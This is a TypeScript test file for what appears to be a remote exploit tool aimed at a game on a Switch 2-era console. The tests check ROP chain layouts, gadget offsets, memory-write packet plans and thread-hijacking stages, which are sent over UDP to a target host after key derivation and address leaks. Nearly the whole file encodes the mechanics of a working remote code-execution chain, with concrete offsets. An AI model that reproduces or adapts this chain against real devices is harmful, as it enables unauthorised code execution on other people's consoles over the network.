import * as assert from "node:assert/strict";
import { test } from "node:test";
import { buildApplicationErrorArg } from "../../../src/core/error_arg.ts";
import type { Logger } from "../../../src/core/logger.ts";
import type { UdpSocket } from "../../../src/core/udp.ts";
import type { WValues } from "../../../src/core/wire.ts";
import { makeTestOptions } from "../../helpers/options.ts";
import { runExploitAuto, type AutoDeps } from "../../../src/versions/auto.ts";
import { V304_PROFILE } from "../../../src/versions/v304/profile.ts";
import {
  V305_BRIDGE_CONTEXT_OFFSETS,
  V305_BRIDGE_CORE_QWORD,
  V305_BRIDGE_FOREVER_NS,
  V305_BRIDGE_FS_SMOKE_PATH,
  V305_BRIDGE_FS_SMOKE_PATH_QWORDS,
  V305_BRIDGE_LAYOUT,
  V305_BRIDGE_LOOP_SLEEP_NS,
  V305_BRIDGE_MAIN_OFFSETS,
  V305_BRIDGE_OBJECT_OFFSETS,
  V305_BRIDGE_PRIORITY,
  V305_BRIDGE_ROP_OFFSETS,
  V305_BRIDGE_SDK_OFFSETS,
  V305_BRIDGE_THREAD_NAME_QWORD,
  V305_BRIDGE_THREAD_STACK_SIZE,
  buildV305BridgePlan,
  sendV305ThreadBridgePackets
} from "../../../src/versions/v304/bridge.ts";
import { resolveRuntimeProfile, V401_PROFILE } from "../../../src/versions/index.ts";
import { V305_PROFILE } from "../../../src/versions/v305/profile.ts";

const MAIN_BASE = 0x8504000n;
const NATIVE_SDK_BASE = MAIN_BASE + 0x1a49000n;
const LOGGER: Logger = { info: () => {}, debug: () => {} };

function writeAt(plan: ReturnType<typeof buildV305BridgePlan>, layoutOffset: number) {
  const matches = plan.writes.filter((write) => write.layoutOffset === layoutOffset);
  assert.equal(matches.length, 1, `expected exactly one write at layout+0x${layoutOffset.toString(16)}`);
  return matches[0];
}

function assertPlanWritesValid(plan: ReturnType<typeof buildV305BridgePlan>, S: bigint): void {
  const seen = new Set<number>();
  for (const write of plan.writes) {
    assert.equal(seen.has(write.layoutOffset), false, `duplicate write layout+0x${write.layoutOffset.toString(16)}`);
    seen.add(write.layoutOffset);
    assert.equal(write.layoutOffset & 7, 0);
    assert.ok(write.address >= S && write.address + 8n <= S + 0x2000n);
    assert.equal(write.address, S + BigInt(write.layoutOffset));
    assert.equal(write.mainRelativeOffset, 0x129b000n + BigInt(write.layoutOffset));
    assert.equal(write.packet.length, 0x3e4);
    const payload = write.packet.subarray(0x54);
    assert.equal(payload.readBigUInt64LE(0x348), write.value);
    assert.equal(payload.readBigUInt64LE(0x350), write.address);
    assert.equal(payload.readBigUInt64LE(0x360), MAIN_BASE + 0x73c40n);
    assert.equal(payload.readBigUInt64LE(0x368 + 0x18), MAIN_BASE + 0x10ccn);
  }
}

test("v3.0.5 layout covers all three ROP chains and the three contexts without overlap", () => {
  const L = V305_BRIDGE_LAYOUT;
  assert.equal(L.rop0, 0x1040);
  assert.equal(L.rop1, 0x1080);
  assert.equal(L.loopRop, 0x10e0);
  assert.equal(L.appError, 0x1140);
  assert.equal(L.object, 0x1980);
  assert.equal(L.fsContext, 0x1b90);
  assert.equal(L.loopContext, 0x1da0);
  assert.equal(L.vtable, 0x1fb0);
  assert.equal(L.threadName, 0x1fc8);
  assert.equal(L.stackMeta, 0x1fd0);
  assert.equal(L.fsPath, 0x1fe8);
  assert.equal(L.fsOut, 0x1ff8);
  assert.ok(L.rop0 + 0x40 <= L.rop1);
  assert.ok(L.rop1 + 0x60 <= L.loopRop);
  assert.ok(L.loopRop + 0x60 <= L.appError);
  assert.ok(L.appError + 0x840 <= L.object);
  assert.ok(L.object + 0x210 <= L.fsContext);
  assert.ok(L.fsContext + 0x210 <= L.loopContext);
  assert.ok(L.loopContext + 0x210 <= L.vtable);
  assert.ok(L.vtable + 0x18 <= L.threadName);
  assert.ok(L.threadName + 8 <= L.stackMeta);
  assert.ok(L.stackMeta + 0x18 <= L.fsPath);
  assert.ok(L.fsPath + 16 <= L.fsOut);
  assert.ok(L.fsOut + 8 <= L.windowSize);
  // Lowest staged ROP SP main+0x129c040; zero run starts main+0x129a943.
  assert.equal(0x129b000 + L.rop0, 0x129c040);
  assert.equal(0x129c040 - 0x129a943, 0x16fd);
});

test("fs-loop plan: GetEntryType -> ShowApplicationError -> persistent loop contexts", () => {
  const text = "Mario Kristmas!";
  const plan = buildV305BridgePlan(text, MAIN_BASE, V305_PROFILE, { mode: "fs-loop" });
  const S = MAIN_BASE + 0x129b000n;
  const rop0 = S + BigInt(V305_BRIDGE_LAYOUT.rop0);
  const rop1 = S + BigInt(V305_BRIDGE_LAYOUT.rop1);
  const loopRop = S + BigInt(V305_BRIDGE_LAYOUT.loopRop);
  const appErr = S + BigInt(V305_BRIDGE_LAYOUT.appError);
  const obj = S + BigInt(V305_BRIDGE_LAYOUT.object);
  const fsCtx = S + BigInt(V305_BRIDGE_LAYOUT.fsContext);
  const loopCtx = S + BigInt(V305_BRIDGE_LAYOUT.loopContext);
  const vtable = S + BigInt(V305_BRIDGE_LAYOUT.vtable);
  const name = S + BigInt(V305_BRIDGE_LAYOUT.threadName);
  const stackMeta = S + BigInt(V305_BRIDGE_LAYOUT.stackMeta);
  const fsPath = S + BigInt(V305_BRIDGE_LAYOUT.fsPath);
  const fsOut = S + BigInt(V305_BRIDGE_LAYOUT.fsOut);

  assert.equal(plan.mode, "fs-loop");
  assert.equal(plan.scratchRelative, 0x129b000n);
  assert.equal(plan.scratchAbs, S);
  assert.equal(plan.sdkBase, NATIVE_SDK_BASE);
  assert.equal(plan.rop0Abs, rop0);
  assert.equal(plan.rop1Abs, rop1);
  assert.equal(plan.loopRopAbs, loopRop);
  assert.equal(plan.appErrorAbs, appErr);
  assert.equal(plan.objectAbs, obj);
  assert.equal(plan.fsContextAbs, fsCtx);
  assert.equal(plan.loopContextAbs, loopCtx);
  assert.equal(plan.vtableAbs, vtable);
  assert.equal(plan.threadNameAbs, name);
  assert.equal(plan.stackMetaAbs, stackMeta);
  assert.equal(plan.fsPathAbs, fsPath);
  assert.equal(plan.fsOutAbs, fsOut);
  assert.equal(plan.threadStackSize, 0x4000);
  assert.equal(plan.threadLauncherAbs, MAIN_BASE + 0x573a90n);
  assert.equal(plan.restoreContextAbs, NATIVE_SDK_BASE + 0x39cc5cn);
  assert.equal(plan.callGadgetAbs, NATIVE_SDK_BASE + 0x39a068n);
  assert.equal(plan.showApplicationErrorAbs, NATIVE_SDK_BASE + 0x11a770n);
  assert.equal(plan.sleepThreadAbs, NATIVE_SDK_BASE + 0x904f8n);
  assert.equal(plan.getEntryTypeAbs, NATIVE_SDK_BASE + 0x4ff30n);
  assertPlanWritesValid(plan, S);

  // ApplicationErrorArg stores.
  const appStores = buildApplicationErrorArg(text).stores;
  assert.equal(plan.appErrorStores.length, appStores.length);
  for (const store of appStores) {
    const write = writeAt(plan, V305_BRIDGE_LAYOUT.appError + store.offset);
    assert.equal(write.address, appErr + BigInt(store.offset));
    assert.equal(write.value, store.value);
  }

  // Common data.
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.vtable + 0x10).value, NATIVE_SDK_BASE + 0x39cc5cn);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.threadName).value, V305_BRIDGE_THREAD_NAME_QWORD);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.stackMeta + 0x00).value, 0n);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.stackMeta + 0x08).value, 0n);
  assert.equal(V305_BRIDGE_FS_SMOKE_PATH, "content:/");
  assert.equal(V305_BRIDGE_FS_SMOKE_PATH_QWORDS[0], 0x3a746e65746e6f63n); // "content:"
  assert.equal(V305_BRIDGE_FS_SMOKE_PATH_QWORDS[1], 0x2fn); // "/\0..."
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.fsPath).value, 0x3a746e65746e6f63n);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.fsPath + 8).value, 0x2fn);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.fsOut).value, 0n);

  const rop1At = (offset: number) => V305_BRIDGE_LAYOUT.rop1 + offset;
  const loopAt = (offset: number) => V305_BRIDGE_LAYOUT.loopRop + offset;
  // rop1: after GetEntryType -> ShowApplicationError; after ShowApp -> restore loopContext.
  assert.equal(writeAt(plan, rop1At(V305_BRIDGE_ROP_OFFSETS.frame0X20)).value, NATIVE_SDK_BASE + 0x11a770n);
  assert.equal(writeAt(plan, rop1At(V305_BRIDGE_ROP_OFFSETS.frame0X19)).value, appErr);
  assert.equal(writeAt(plan, rop1At(V305_BRIDGE_ROP_OFFSETS.frame0X30)).value, NATIVE_SDK_BASE + 0x39a068n);
  assert.equal(writeAt(plan, rop1At(V305_BRIDGE_ROP_OFFSETS.frame1X20)).value, NATIVE_SDK_BASE + 0x39cc5cn);
  assert.equal(writeAt(plan, rop1At(V305_BRIDGE_ROP_OFFSETS.frame1X19)).value, loopCtx);
  assert.equal(writeAt(plan, rop1At(V305_BRIDGE_ROP_OFFSETS.frame1X30)).value, NATIVE_SDK_BASE + 0x39a068n);
  // loopRop: after GetEntryType -> SleepThread; after Sleep -> restore loopContext.
  assert.equal(writeAt(plan, loopAt(V305_BRIDGE_ROP_OFFSETS.frame0X20)).value, NATIVE_SDK_BASE + 0x904f8n);
  assert.equal(writeAt(plan, loopAt(V305_BRIDGE_ROP_OFFSETS.frame0X19)).value, V305_BRIDGE_LOOP_SLEEP_NS);
  assert.equal(writeAt(plan, loopAt(V305_BRIDGE_ROP_OFFSETS.frame0X30)).value, NATIVE_SDK_BASE + 0x39a068n);
  assert.equal(writeAt(plan, loopAt(V305_BRIDGE_ROP_OFFSETS.frame1X20)).value, NATIVE_SDK_BASE + 0x39cc5cn);
  assert.equal(writeAt(plan, loopAt(V305_BRIDGE_ROP_OFFSETS.frame1X19)).value, loopCtx);
  assert.equal(writeAt(plan, loopAt(V305_BRIDGE_ROP_OFFSETS.frame1X30)).value, NATIVE_SDK_BASE + 0x39a068n);

  // Initial launcher object/context starts with GetEntryType(fsOut, path).
  const objAt = (offset: number) => V305_BRIDGE_LAYOUT.object + offset;
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.vtable)).value, vtable);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.x1)).value, fsPath);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.threadName)).value, name);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.stackMeta)).value, stackMeta);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.priority)).value, BigInt(V305_BRIDGE_PRIORITY));
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.stackSize)).value, BigInt(V305_BRIDGE_THREAD_STACK_SIZE));
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.coreArg)).value, V305_BRIDGE_CORE_QWORD);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.x19)).value, fsOut);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.x20)).value, NATIVE_SDK_BASE + 0x4ff30n);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.sp)).value, rop1);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.pc)).value, NATIVE_SDK_BASE + 0x39a068n);

  // Loop context.
  const ctxAt = (base: number, offset: number) => base + offset;
  assert.equal(writeAt(plan, ctxAt(V305_BRIDGE_LAYOUT.loopContext, V305_BRIDGE_CONTEXT_OFFSETS.x1)).value, fsPath);
  assert.equal(writeAt(plan, ctxAt(V305_BRIDGE_LAYOUT.loopContext, V305_BRIDGE_CONTEXT_OFFSETS.x19)).value, fsOut);
  assert.equal(writeAt(plan, ctxAt(V305_BRIDGE_LAYOUT.loopContext, V305_BRIDGE_CONTEXT_OFFSETS.x20)).value, NATIVE_SDK_BASE + 0x4ff30n);
  assert.equal(writeAt(plan, ctxAt(V305_BRIDGE_LAYOUT.loopContext, V305_BRIDGE_CONTEXT_OFFSETS.sp)).value, loopRop);
  assert.equal(writeAt(plan, ctxAt(V305_BRIDGE_LAYOUT.loopContext, V305_BRIDGE_CONTEXT_OFFSETS.pc)).value, NATIVE_SDK_BASE + 0x39a068n);

  // No writes into unused rop0 or fsContext in fs-loop mode.
  assert.equal(plan.writes.some((w) => w.layoutOffset >= V305_BRIDGE_LAYOUT.rop0 && w.layoutOffset < V305_BRIDGE_LAYOUT.rop1), false);
  assert.equal(plan.writes.some((w) => w.layoutOffset >= V305_BRIDGE_LAYOUT.fsContext && w.layoutOffset < V305_BRIDGE_LAYOUT.loopContext), false);

  // Launch packet.
  assert.equal(plan.totalPackets, plan.writes.length + 1);
  assert.equal(plan.threadLaunchPacket.length, 0x3e4);
  assert.equal(plan.threadLaunchResult.callTarget, MAIN_BASE + 0x573a90n);
  assert.equal(plan.threadLaunchResult.callArg, obj);
  assert.equal(plan.threadLaunchResult.call3Gadget, NATIVE_SDK_BASE + 0x39a068n);
  assert.equal(plan.threadLaunchResult.popG2, MAIN_BASE + 0x10ccn);
  const lastPayload = plan.threadLaunchPacket.subarray(0x54);
  assert.equal(lastPayload.readBigUInt64LE(0x348), MAIN_BASE + 0x573a90n);
  assert.equal(lastPayload.readBigUInt64LE(0x350), obj);
  assert.equal(lastPayload.readBigUInt64LE(0x360), NATIVE_SDK_BASE + 0x39a068n);
});

test("diagnostic plan: ShowApp#1 -> fsContext -> GetEntryType -> ShowApp#2 -> loop", () => {
  const text = "Thread OK";
  const plan = buildV305BridgePlan(text, MAIN_BASE, V305_PROFILE, { mode: "diagnostic" });
  const S = MAIN_BASE + 0x129b000n;
  const fsCtx = S + BigInt(V305_BRIDGE_LAYOUT.fsContext);
  const loopCtx = S + BigInt(V305_BRIDGE_LAYOUT.loopContext);
  const rop0 = S + BigInt(V305_BRIDGE_LAYOUT.rop0);
  const rop1 = S + BigInt(V305_BRIDGE_LAYOUT.rop1);
  const loopRop = S + BigInt(V305_BRIDGE_LAYOUT.loopRop);
  const appErr = S + BigInt(V305_BRIDGE_LAYOUT.appError);
  const obj = S + BigInt(V305_BRIDGE_LAYOUT.object);
  const fsPath = S + BigInt(V305_BRIDGE_LAYOUT.fsPath);
  const fsOut = S + BigInt(V305_BRIDGE_LAYOUT.fsOut);
  const name = S + BigInt(V305_BRIDGE_LAYOUT.threadName);
  const stackMeta = S + BigInt(V305_BRIDGE_LAYOUT.stackMeta);
  const vtable = S + BigInt(V305_BRIDGE_LAYOUT.vtable);

  assert.equal(plan.mode, "diagnostic");
  assertPlanWritesValid(plan, S);

  const objAt = (offset: number) => V305_BRIDGE_LAYOUT.object + offset;
  // Initial context calls ShowApplicationError(appError) with SP=rop0.
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.vtable)).value, vtable);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.x1)).value, fsPath);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.threadName)).value, name);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.stackMeta)).value, stackMeta);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.x19)).value, appErr);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.x20)).value, NATIVE_SDK_BASE + 0x11a770n);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.sp)).value, rop0);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.pc)).value, NATIVE_SDK_BASE + 0x39a068n);

  // rop0 after ShowApp#1: restore fsContext.
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.rop0 + V305_BRIDGE_ROP_OFFSETS.frame0X20).value, NATIVE_SDK_BASE + 0x39cc5cn);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.rop0 + V305_BRIDGE_ROP_OFFSETS.frame0X19).value, fsCtx);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.rop0 + V305_BRIDGE_ROP_OFFSETS.frame0X30).value, NATIVE_SDK_BASE + 0x39a068n);

  // fsContext calls GetEntryType(fsOut, path) with SP=rop1.
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.fsContext + V305_BRIDGE_CONTEXT_OFFSETS.x1).value, fsPath);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.fsContext + V305_BRIDGE_CONTEXT_OFFSETS.x19).value, fsOut);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.fsContext + V305_BRIDGE_CONTEXT_OFFSETS.x20).value, NATIVE_SDK_BASE + 0x4ff30n);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.fsContext + V305_BRIDGE_CONTEXT_OFFSETS.sp).value, rop1);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.fsContext + V305_BRIDGE_CONTEXT_OFFSETS.pc).value, NATIVE_SDK_BASE + 0x39a068n);

  // rop1: after GetEntryType -> ShowApp#2; after ShowApp#2 -> restore loopContext.
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.rop1 + V305_BRIDGE_ROP_OFFSETS.frame0X20).value, NATIVE_SDK_BASE + 0x11a770n);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.rop1 + V305_BRIDGE_ROP_OFFSETS.frame0X19).value, appErr);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.rop1 + V305_BRIDGE_ROP_OFFSETS.frame0X30).value, NATIVE_SDK_BASE + 0x39a068n);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.rop1 + V305_BRIDGE_ROP_OFFSETS.frame1X20).value, NATIVE_SDK_BASE + 0x39cc5cn);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.rop1 + V305_BRIDGE_ROP_OFFSETS.frame1X19).value, loopCtx);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.rop1 + V305_BRIDGE_ROP_OFFSETS.frame1X30).value, NATIVE_SDK_BASE + 0x39a068n);

  // loopRop and loopContext.
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.loopRop + V305_BRIDGE_ROP_OFFSETS.frame0X20).value, NATIVE_SDK_BASE + 0x904f8n);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.loopRop + V305_BRIDGE_ROP_OFFSETS.frame0X19).value, V305_BRIDGE_LOOP_SLEEP_NS);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.loopRop + V305_BRIDGE_ROP_OFFSETS.frame1X19).value, loopCtx);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.loopContext + V305_BRIDGE_CONTEXT_OFFSETS.sp).value, loopRop);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.loopContext + V305_BRIDGE_CONTEXT_OFFSETS.x20).value, NATIVE_SDK_BASE + 0x4ff30n);

  assert.equal(plan.threadLaunchResult.callArg, obj);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.fsPath).value, 0x3a746e65746e6f63n);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.fsPath + 8).value, 0x2fn);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.fsOut).value, 0n);
});

test("show-only plan: ShowApplicationError -> SleepThread(forever), no FS context/loop writes", () => {
  const text = "Thread OK";
  const plan = buildV305BridgePlan(text, MAIN_BASE, V305_PROFILE, { mode: "show-only" });
  const S = MAIN_BASE + 0x129b000n;
  const rop0 = S + BigInt(V305_BRIDGE_LAYOUT.rop0);
  const appErr = S + BigInt(V305_BRIDGE_LAYOUT.appError);
  assert.equal(plan.mode, "show-only");
  assertPlanWritesValid(plan, S);

  const objAt = (offset: number) => V305_BRIDGE_LAYOUT.object + offset;
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.x19)).value, appErr);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.x20)).value, NATIVE_SDK_BASE + 0x11a770n);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.sp)).value, rop0);
  assert.equal(writeAt(plan, objAt(V305_BRIDGE_OBJECT_OFFSETS.pc)).value, NATIVE_SDK_BASE + 0x39a068n);
  assert.equal(plan.writes.some((w) => w.layoutOffset === V305_BRIDGE_LAYOUT.object + V305_BRIDGE_OBJECT_OFFSETS.x1), false);

  // Continuation after ShowApplicationError: SleepThread(INT64_MAX).
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.rop0 + V305_BRIDGE_ROP_OFFSETS.frame0X20).value, NATIVE_SDK_BASE + 0x904f8n);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.rop0 + V305_BRIDGE_ROP_OFFSETS.frame0X19).value, V305_BRIDGE_FOREVER_NS);
  assert.equal(writeAt(plan, V305_BRIDGE_LAYOUT.rop0 + V305_BRIDGE_ROP_OFFSETS.frame0X30).value, NATIVE_SDK_BASE + 0x39a068n);

  for (const region of [
    [V305_BRIDGE_LAYOUT.rop1, V305_BRIDGE_LAYOUT.appError],
    [V305_BRIDGE_LAYOUT.fsContext, V305_BRIDGE_LAYOUT.loopContext],
    [V305_BRIDGE_LAYOUT.loopContext, V305_BRIDGE_LAYOUT.vtable],
    [V305_BRIDGE_LAYOUT.fsPath, V305_BRIDGE_LAYOUT.fsOut],
    [V305_BRIDGE_LAYOUT.fsOut, V305_BRIDGE_LAYOUT.windowSize]
  ]) {
    assert.equal(
      plan.writes.some((w) => w.layoutOffset >= region[0] && w.layoutOffset < region[1]),
      false,
      `unexpected write in [0x${region[0].toString(16)},0x${region[1].toString(16)})`
    );
  }
});

test("v3.0.5 bridge plan uses runtime Switch 2 compat SDK base automatically", () => {
  const compatMainBase = 0x8505000n;
  const runtimeProfile = resolveRuntimeProfile(V305_PROFILE, compatMainBase);
  assert.notEqual(runtimeProfile, V305_PROFILE);
  const compatSdkBase = compatMainBase + BigInt(runtimeProfile.sdkBaseFromMain);
  assert.equal(runtimeProfile.sdkBaseFromMain, 0xf3e0000);

  const plan = buildV305BridgePlan("Thread OK", compatMainBase, runtimeProfile, { mode: "diagnostic" });
  assert.equal(plan.sdkBase, compatSdkBase);
  assert.equal(plan.restoreContextAbs, compatSdkBase + 0x39cc5cn);
  assert.equal(plan.callGadgetAbs, compatSdkBase + 0x39a068n);
  assert.equal(plan.showApplicationErrorAbs, compatSdkBase + 0x11a770n);
  assert.equal(plan.sleepThreadAbs, compatSdkBase + 0x904f8n);
  assert.equal(plan.getEntryTypeAbs, compatSdkBase + 0x4ff30n);
  assert.equal(plan.threadLaunchResult.call3Gadget, compatSdkBase + 0x39a068n);
  assert.equal(plan.threadLaunchResult.popG2, compatMainBase + 0x10ccn);
  assert.equal(plan.threadLauncherAbs, compatMainBase + 0x573a90n);
  assert.equal(plan.objectAbs, compatMainBase + 0x129b000n + BigInt(V305_BRIDGE_LAYOUT.object));
});

test("v3.0.5 bridge builder fails closed on wrong profiles, oversized text and misaligned mainBase", () => {
  assert.throws(() => buildV305BridgePlan("x".repeat(37), MAIN_BASE, V305_PROFILE), /at most 36/);
  assert.doesNotThrow(() => buildV305BridgePlan("x".repeat(36), MAIN_BASE, V305_PROFILE));
  assert.throws(() => buildV305BridgePlan("x", MAIN_BASE, V304_PROFILE), /only supports profile 3\.0\.5/);
  assert.throws(() => buildV305BridgePlan("x", MAIN_BASE, V401_PROFILE), /requires a v3 B-1 profile/);
  assert.throws(
    () => buildV305BridgePlan("x", MAIN_BASE + 0x123n, V305_PROFILE),
    /page-aligned mainBase/
  );
  const changedScratchProfile = {
    ...V305_PROFILE,
    offsets: { ...V305_PROFILE.offsets, scratch: 0x129c000 }
  };
  assert.throws(
    () => buildV305BridgePlan("x", MAIN_BASE, changedScratchProfile),
    /expects scratch main\+0x129b000/
  );
  assert.throws(
    () => buildV305BridgePlan("x", MAIN_BASE, V305_PROFILE, { mode: "bogus" as never }),
    /Unknown v3\.0\.5 thread bridge mode/
  );
});

class FakeSocket {
  sent: Array<{ data: Buffer; port: number; host: string }> = [];
  closed = false;

  async send(data: Buffer, port: number, host: string): Promise<number> {
    this.sent.push({ data: Buffer.from(data), port, host });
    return data.length;
  }

  async close(): Promise<void> {
    this.closed = true;
  }

  boundAddress(): string {
    return "127.0.0.1:45124";
  }
}

function asUdp(socket: FakeSocket): UdpSocket {
  return socket as unknown as UdpSocket;
}

const W: WValues = { w20: 0xc0a8016c0000c000n, w28: 0x18083206, w2c: 0x016cc000 };

test("sendV305ThreadBridgePackets sends one 100 ms-gapped V3-A packet per qword then the V3-B launch", async () => {
  const options = makeTestOptions(["--text", "Thread OK"]);
  const socket = new FakeSocket();
  const delays: number[] = [];
  const plan = buildV305BridgePlan(options.text, MAIN_BASE, V305_PROFILE, { mode: "diagnostic" });
  const summary = await sendV305ThreadBridgePackets(
    options,
    V305_PROFILE,
    socket as unknown as UdpSocket,
    MAIN_BASE,
    LOGGER,
    "[5/6]",
    async (ms) => {
      delays.push(ms);
    },
    "diagnostic"
  );

  assert.equal(socket.sent.length, plan.totalPackets);
  assert.equal(summary.mode, "diagnostic");
  assert.equal(summary.packetsSent, plan.totalPackets);
  assert.equal(summary.stagingPackets, plan.writes.length);
  assert.equal(summary.callTarget, MAIN_BASE + 0x573a90n);
  assert.equal(summary.callArg, plan.objectAbs);
  assert.equal(summary.callPacketLength, 0x3e4);
  assert.equal(summary.lastPacketLength, 0x3e4);
  assert.equal(summary.innerLen, 0x390);
  assert.equal(summary.bodyLen, 0x3a8);
  assert.equal(summary.rawLen, 0x3e4);
  assert.equal(summary.scratchRelative, 0x129b000n);
  assert.equal(summary.callResult.callTarget, MAIN_BASE + 0x573a90n);
  assert.equal(summary.objectAbs, plan.objectAbs);
  assert.equal(summary.loopContextAbs, plan.loopContextAbs);
  assert.equal(summary.fsPathAbs, plan.fsPathAbs);
  assert.equal(summary.fsOutAbs, plan.fsOutAbs);
  assert.equal(summary.rop0Abs, plan.rop0Abs);
  assert.equal(summary.rop1Abs, plan.rop1Abs);
  assert.equal(summary.loopRopAbs, plan.loopRopAbs);
  assert.equal(summary.getEntryTypeAbs, plan.getEntryTypeAbs);
  assert.deepEqual(
    summary.stores.map((store) => store.offset),
    plan.writes.map((write) => write.layoutOffset)
  );

  assert.equal(delays.length, plan.writes.length + 1);
  for (let i = 0; i < plan.writes.length; i += 1) {
    assert.equal(delays[i], 100);
  }
  assert.equal(delays[delays.length - 1], options.waitMs);

  const last = socket.sent[socket.sent.length - 1];
  assert.equal(last.port, options.piaPort);
  assert.equal(last.host, options.targetHost);
  assert.equal(last.data.length, 0x3e4);
  const lastPayload = last.data.subarray(0x54);
  assert.equal(lastPayload.readBigUInt64LE(0x348), MAIN_BASE + 0x573a90n);
  assert.equal(lastPayload.readBigUInt64LE(0x350), plan.objectAbs);
});

test("runExploitAuto v3 hook can replace the display stage with the thread bridge", async () => {
  const socketA = new FakeSocket();
  const socketB = new FakeSocket();
  const delays: number[] = [];
  const options = makeTestOptions(["--text", "Thread OK"]);
  const deps: Partial<AutoDeps> = {
    deriveKPia: (async () => ({
      kPia: Buffer.alloc(16),
      tail: Buffer.alloc(32),
      replyCount: 1
    })) as AutoDeps["deriveKPia"],
    probePlaintextType3: (async () => ({
      reply: false,
      attempts: 2,
      packetsSent: 8,
      timeoutMs: 1000
    })) as AutoDeps["probePlaintextType3"],
    leakType3W: (async () => W) as AutoDeps["leakType3W"],
    runChainALeakRaw: (async () => ({
      vptr: MAIN_BASE + 0x12d3560n,
      socketA: asUdp(socketA)
    })) as AutoDeps["runChainALeakRaw"],
    createUdpSocket: () => asUdp(socketB),
    bindWithContext: (async () => {}) as AutoDeps["bindWithContext"],
    sendK1: (async () => {
      throw new Error("K-1 must not be sent for v3 bridge");
    }) as AutoDeps["sendK1"],
    sendL3: (async () => {
      throw new Error("L-3 must not be sent for v3 bridge");
    }) as unknown as AutoDeps["sendL3"],
    stageN1Display: (async () => {
      throw new Error("N-1 must not be staged for v3 bridge");
    }) as AutoDeps["stageN1Display"],
    delay: (async (ms) => {
      delays.push(ms);
    }) as AutoDeps["delay"],
    sendV3Display: (options, profile, socketB, mainBase, logger, stageLabel, delayFn) =>
      sendV305ThreadBridgePackets(options, profile, socketB, mainBase, logger, stageLabel, delayFn, "diagnostic"),
    v3DisplayDescription: "test bridge stage",
    v3DoneDescription: "test bridge done",
    enforceDisplayProfile: (profile) => {
      assert.equal(profile.id, "3.0.5");
    }
  };
  const plan = buildV305BridgePlan(options.text, MAIN_BASE, V305_PROFILE, { mode: "diagnostic" });
  const result = await runExploitAuto(options, LOGGER, deps);
  assert.equal(result.profileId, "3.0.5");
  assert.equal(result.family, "v3");
  assert.equal(result.mainBase, MAIN_BASE);
  assert.equal(result.stagingPackets, plan.writes.length);
  assert.equal(result.packetsSent, plan.totalPackets);
  assert.equal(result.callTarget, MAIN_BASE + 0x573a90n);
  assert.equal(result.callArg, plan.objectAbs);
  assert.equal(result.scratch, MAIN_BASE + 0x129b000n);
  assert.equal(result.scratchRelative, 0x129b000n);
  assert.equal(socketB.sent.length, plan.totalPackets);
  assert.equal(socketA.closed, true);
  assert.equal(socketB.closed, true);
  assert.equal(delays.filter((ms) => ms === 100).length, plan.writes.length);
  assert.equal(delays[delays.length - 1], options.waitMs);
});
